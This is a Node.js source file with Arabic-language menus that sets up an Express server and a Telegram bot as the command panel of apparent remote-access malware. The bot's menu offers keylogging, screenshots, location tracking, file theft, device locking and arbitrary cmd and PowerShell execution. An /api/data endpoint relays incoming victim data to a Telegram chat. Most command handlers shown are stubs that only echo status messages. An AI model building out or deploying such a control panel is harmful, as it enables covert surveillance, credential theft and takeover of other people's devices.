const express = require('express');
const TelegramBot = require('node-telegram-bot-api');
const app = express();

const TELEGRAM_TOKEN = "ضع_توكن_البوت_هنا";
const bot = new TelegramBot(TELEGRAM_TOKEN, { polling: true });

app.use(express.static('public'));
app.use(express.json());

// أوامر التليجرام
bot.onText(/\/start/, (msg) => {
    bot.sendMessage(msg.chat.id, `🎮 أوامر التحكم:

📊 معلومات النظام:
/info - معلومات الجهاز
/screenshot - لقطة شاشة
/location - الموقع

📁 الملفات:
/files - عرض الملفات
/download - تحميل الملفات

🎛️ التحكم:
/processes - العمليات
/keylog - تسجيل الضغطات
/alert "نص" - إرسال إشعار
/lock - قفل الجهاز

⚡ أوامر:
/cmd "أمر" - تنفيذ أمر
/powershell "أمر" - تنفيذ PowerShell
`);
});

bot.onText(/\/info/, (msg) => {
    bot.sendMessage(msg.chat.id, "🖥️ جاري جمع معلومات النظام...");
});

bot.onText(/\/screenshot/, (msg) => {
    bot.sendMessage(msg.chat.id, "📸 جاري أخذ لقطة الشاشة...");
});

bot.onText(/\/location/, (msg) => {
    bot.sendMessage(msg.chat.id, "📍 جاري تحديد الموقع...");
});

bot.onText(/\/files/, (msg) => {
    bot.sendMessage(msg.chat.id, "📁 جاري عرض الملفات...");
});

bot.onText(/\/alert (.+)/, (msg, match) => {
    const message = match[1];
    bot.sendMessage(msg.chat.id, `🔔 تم إرسال الإشعار: ${message}`);
});

bot.onText(/\/cmd (.+)/, (msg, match) => {
    const command = match[1];
    bot.sendMessage(msg.chat.id, `⚡ تنفيذ الأمر: ${command}`);
});

app.post('/api/data', (req, res) => {
    const { chatId, message, data } = req.body;
    bot.sendMessage(chatId, `📱 ${message}\n${JSON.stringify(data, null, 2)}`);
    res.json({ success: true });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`✅ الخادم يعمل على port ${PORT}`);
});